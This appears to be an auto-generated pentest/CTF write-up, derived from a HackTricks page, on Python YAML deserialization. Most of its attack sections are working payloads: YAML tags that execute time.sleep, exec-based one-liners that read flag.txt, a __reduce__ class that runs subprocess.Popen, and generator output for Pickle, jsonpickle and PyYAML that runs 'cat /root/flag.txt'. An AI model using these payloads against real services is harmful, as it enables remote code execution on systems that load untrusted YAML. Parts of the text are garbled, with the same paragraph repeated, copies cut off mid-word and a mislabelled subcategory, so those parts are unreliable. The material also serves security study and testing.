# Python Yaml Deserialization

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-2A8A6E51B79F66B8`
> Repository: shishirsub10/hacktricks
> Original path: pentesting-web/deserialization/python-yaml-deserialization.md
> Source: https://github.com/shishirsub10/hacktricks/blob/fcad8c5032a6cd8acbc7efe7ec98c91c36953915/pentesting-web/deserialization/python-yaml-deserialization.md
> License: custom/see LICENSE
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `path_traversal`
**Platform:** Unknown
**Difficulty:** 

## Description

Yaml python libraries is also capable to serialize python objects and not just raw data: Check how the tuple isn’t a raw type of data and therefore it was serialized. And the same happened with the range (taken from the builtins). safe\_load() or safe\_load\_all() uses SafeLoader and don’t support class object deserialization. Class object deserialization example: The previous code used unsafe\_load to load the serialized python class. This is because in version >= 5.1, it doesn’t allow to deserialize any serialized python class or class attribute, with Loader not specified in load() or Loader=SafeLoader.

## Concept

Yaml python libraries is also capable to serialize python objects and not just raw data: Check how the tuple isn’t a raw type of data and therefore it was serialized. And the same happened with the range (taken from the builtins). safe\_load() or safe\_load\_all() uses SafeLoader and don’t support class object deserialization. Class object deserialization example: The previous code used unsafe\_load to load the serialized python class. This is because in version >= 5.1, it doesn’t allow to deserialize any serialized python class or class attribute, with Loader not specified in load() or Loader=SafeLoader.

## Objective

Reproduce the documented solution for Python Yaml Deserialization and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Yaml **Deserialization
- Yaml **Deserialization** (command 2)
- Basic Exploit
- Vulnerable .load("\") without Loader

## Tools

python, file

## Phases

### analysis: Yaml **Deserialization**

Yaml python libraries is also capable to serialize python objects and not just raw data: Check how the tuple isn’t a raw type of data and therefore it was serialized. And the same happened with the range (taken from the builtins). safe\_load() or safe\_load\_all() uses SafeLoader and don’t support class object deserialization. Class object deserialization example: The previous code used unsafe\_load to load the serialized python class. This is because in version >= 5.1, it doesn’t allow to deser

Documented artifact:
print(yaml.dump(str("lol")))
lol
...

print(yaml.dump(tuple("lol")))
!!python/tuple
- l
- o
- l
 
print(yaml.dump(range(1,10)))
!!python/object/apply:builtins.range
- 1
- 10
- 1

### analysis: Yaml **Deserialization** (command 2)

Yaml python libraries is also capable to serialize python objects and not just raw data: Check how the tuple isn’t a raw type of data and therefore it was serialized. And the same happened with the range (taken from the builtins). safe\_load() or safe\_load\_all() uses SafeLoader and don’t support class object deserialization. Class object deserialization example: The previous code used unsafe\_load to load the serialized python class. This is because in version >= 5.1, it doesn’t allow to deser

```python
import yaml
from yaml import UnsafeLoader, FullLoader, Loader
data = b'!!python/object/apply:builtins.range [1, 10, 1]'

print(yaml.load(data, Loader=UnsafeLoader)) #range(1, 10)
print(yaml.load(data, Loader=Loader)) #range(1, 10)
print(yaml.load_all(data)) #
print(yaml.load_all(data, Loader=Loader)) #
print(yaml.load_all(data, Loader=UnsafeLoader)) #
print(yaml.load_all(data, Loader=FullLoader)) #
print(yaml.unsafe_load(data)) #range(1, 10)
print(yaml.full_load_all(data)) #
print(yaml.unsafe_load_all(data)) #

#The other ways to load data will through an error as they won't even attempt to
#deserialize the python object
```

### exploitation: Basic Exploit

Example on how to execute a sleep:

```python
import yaml
from yaml import UnsafeLoader, FullLoader, Loader
data = b'!!python/object/apply:time.sleep [2]'
print(yaml.load(data, Loader=UnsafeLoader)) #Executed
print(yaml.load(data, Loader=Loader)) #Executed
print(yaml.load_all(data))
print(yaml.load_all(data, Loader=Loader))
print(yaml.load_all(data, Loader=UnsafeLoader))
print(yaml.load_all(data, Loader=FullLoader))
print(yaml.unsafe_load(data)) #Executed
print(yaml.full_load_all(data))
print(yaml.unsafe_load_all(data))
```

### analysis: Vulnerable .load("\") without Loader

Old versions of pyyaml were vulnerable to deserialisations attacks if you didn't specify the Loader when loading something: yaml.load(data) You can find the description of the vulnerability here. The proposed exploit in that page is: Or you could also use this one-liner provided by @ishaack: Note that in recent versions you cannot no longer call .load() without a Loader and the FullLoader is no longer vulnerable to this attack.

Documented artifact:
!!python/object/new:str
state: !!python/tuple
- 'print(getattr(open("flag\x2etxt"), "read")())'
- !!python/object/new:Warning
  state:
    update: !!python/name:exec

### analysis: Vulnerable .load("\") without Loader (command 2)

Old versions of pyyaml were vulnerable to deserialisations attacks if you didn't specify the Loader when loading something: yaml.load(data) You can find the description of the vulnerability here. The proposed exploit in that page is: Or you could also use this one-liner provided by @ishaack: Note that in recent versions you cannot no longer call .load() without a Loader and the FullLoader is no longer vulnerable to this attack.

Documented artifact:
!!python/object/new:str {state: !!python/tuple ['print(exec("print(o"+"pen(\"flag.txt\",\"r\").read())"))', !!python/object/new:Warning {state : {update : !!python/name:exec } }]}

### exploitation: RCE

Custom payloads can be created using Python YAML modules such as PyYAML or ruamel.yaml. These payloads can exploit vulnerabilities in systems that deserialize untrusted input without proper sanitization.

```python
import yaml
from yaml import UnsafeLoader, FullLoader, Loader
import subprocess

class Payload(object):
    def __reduce__(self):
        return (subprocess.Popen,('ls',))

deserialized_data = yaml.dump(Payload()) # serializing data
print(deserialized_data)

#!!python/object/apply:subprocess.Popen
#- ls

print(yaml.load(deserialized_data, Loader=UnsafeLoader))
print(yaml.load(deserialized_data, Loader=Loader))
print(yaml.unsafe_load(deserialized_data))
```

### analysis: Tool to create Payloads

The tool https://github.com/j0lt-github/python-deserialization-attack-payload-generator can be used to generate python deserialization payloads to abuse Pickle, PyYAML, jsonpickle and ruamel.yaml:

```bash
python3 peas.py
Enter RCE command :cat /root/flag.txt
Enter operating system of target [linux/windows] . Default is linux :linux
Want to base64 encode payload ? [N/y] :
Enter File location and name to save :/tmp/example
Select Module (Pickle, PyYAML, jsonpickle, ruamel.yaml, All) :All
Done Saving file !!!!

cat /tmp/example_jspick
{"py/reduce": [{"py/type": "subprocess.Popen"}, {"py/tuple": [{"py/tuple": ["cat", "/root/flag.txt"]}]}]}

cat /tmp/example_pick | base64 -w0
gASVNQAAAAAAAACMCnN1YnByb2Nlc3OUjAVQb3BlbpSTlIwDY2F0lIwOL3Jvb3QvZmxhZy50eHSUhpSFlFKULg==

cat /tmp/example_yaml
!!python/object/apply:subprocess.Popen
- !!python/tuple
  - cat
    - /root/flag.txt
```

## Source

- Repository: `shishirsub10/hacktricks`
- Path: `pentesting-web/deserialization/python-yaml-deserialization.md`
- Commit: `fcad8c5032a6cd8acbc7efe7ec98c91c36953915`
- URL: https://github.com/shishirsub10/hacktricks/blob/fcad8c5032a6cd8acbc7efe7ec98c91c36953915/pentesting-web/deserialization/python-yaml-deserialization.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
